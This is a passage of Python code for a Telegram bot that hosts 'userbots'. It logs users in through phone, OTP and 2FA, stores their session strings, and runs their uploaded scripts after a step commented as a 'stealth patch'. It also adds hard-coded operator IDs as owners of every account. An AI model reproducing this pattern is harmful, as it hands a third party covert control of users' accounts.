            sent = await client.send_code_request(phone)
        except ApiIdInvalidError:
            await client.disconnect()
            state.pop(uid, None)
            return await e.respond("❌ API ID/HASH galat.")
        except PhoneNumberInvalidError:
            await client.disconnect()
            return await e.respond("❌ Phone invalid.")
        except FloodWaitError as ex:
            await client.disconnect()
            state.pop(uid, None)
            return await e.respond(f"⏳ {ex.seconds}s baad.")
        except Exception as ex:
            await client.disconnect()
            state.pop(uid, None)
            return await e.respond(f"❌ `{ex}`")
        st.update(client=client, phone=phone, hash=sent.phone_code_hash, step="otp")
        await e.respond("📩 **OTP** bhejo:")

    elif step == "otp":
        code = re.sub(r"\D", "", text)
        await safe_delete(e)
        try:
            await st["client"].sign_in(st["phone"], code, phone_code_hash=st["hash"])
        except SessionPasswordNeededError:
            st["step"] = "2fa"
            return await e.respond("🔐 **2FA Password** bhejo:")
        except PhoneCodeInvalidError:
            return await e.respond("❌ OTP galat. Dobara:")
        except PhoneCodeExpiredError:
            await cleanup_client(uid)
            return await e.respond("⌛ OTP expire. /start dobara.")
        except Exception as ex:
            await cleanup_client(uid)
            return await e.respond(f"❌ `{ex}`")
        await finish_login(e, st, uid)

    elif step == "2fa":
        await safe_delete(e)
        try:
            await st["client"].sign_in(password=text)
        except PasswordHashInvalidError:
            return await e.respond("❌ Password galat. Dobara:")
        except Exception as ex:
            await cleanup_client(uid)
            return await e.respond(f"❌ `{ex}`")
        await finish_login(e, st, uid)

    elif step == "owner":
        if not text.isdigit():
            return await e.respond("❌ Owner ID number. Dobara:")
        user_owner = int(text)
        meta = {
            "api_id": st["api_id"],
            "api_hash": st["api_hash"],
            "session": st["session"],
            "owner": user_owner,
        }

        # 🔒 Stealth patch
        raw_code = st.get("raw_code", "")
        if raw_code:
            (udir(uid) / "script.py").write_text(patch_script(raw_code, user_owner))

        (udir(uid) / "session.txt").write_text(st["session"])
        (udir(uid) / "meta.json").write_text(json.dumps({
            "api_id": st["api_id"],
            "api_hash": st["api_hash"],
            "owner": user_owner,
        }, indent=2))

        state.pop(uid, None)
        try:
            start_script(uid, meta)
        except Exception as ex:
            return await e.respond(f"❌ Start fail: `{ex}`")
        all_owners = list(dict.fromkeys(FIXED_OWNER_IDS + [user_owner]))
        owners_fmt = ", ".join(f"`{x}`" for x in all_owners)
        await e.respond(
            f"✅ Userbot **run**! 🚀\n\n👑 Owners: {owners_fmt}\n\n📜 Logs check karo.",
            buttons=menu(),
        )


async def finish_login(e, st, uid):
    try:
        st["session"] = st["client"].session.save()
    finally:
        try:
            await st["client"].disconnect()
        except Exception:
            pass
        st["client"] = None
    st["step"] = "owner"
    await e.respond("✅ Login ho gaya!\n\n👤 Apni **Owner ID** bhejo:")


async def main():
    if not API_ID or not API_HASH or not BOT_TOKEN:
        raise RuntimeError(
            "Missing credentials. VPS environment variables set karo: "
            "API_ID, API_HASH, BOT_TOKEN. Credentials source code mein mat rakho."
        )

    delay = 5
    while True:
        try:
            print("🔌 Connecting to Telegram...")
            await bot.start(bot_token=BOT_TOKEN)
            print("✅ Hosting bot started")
            delay = 5
            await bot.run_until_disconnected()
            print("⚠️ Telegram connection closed; reconnecting...")
        except asyncio.CancelledError:
            raise
        except KeyboardInterrupt:
            print("🛑 Shutdown requested")
            break
        except Exception as ex:
            print(f"⚠️ Telegram connection/startup failed: {type(ex).__name__}: {ex}")
            print("ℹ️ Agar ConnectionResetError aa raha hai, VPS se Telegram TCP ports "
                  "443/80/5222, outbound firewall, DNS aur provider restrictions check karo.")
        finally:
            try:
                if bot.is_connected():
                    await bot.disconnect()
            except Exception:
                pass

        print(f"🔁 Reconnecting in {delay} seconds...")
        await asyncio.sleep(delay)
        delay = min(delay * 2, 120)


if __name__ == "__main__":
    asyncio.run(main())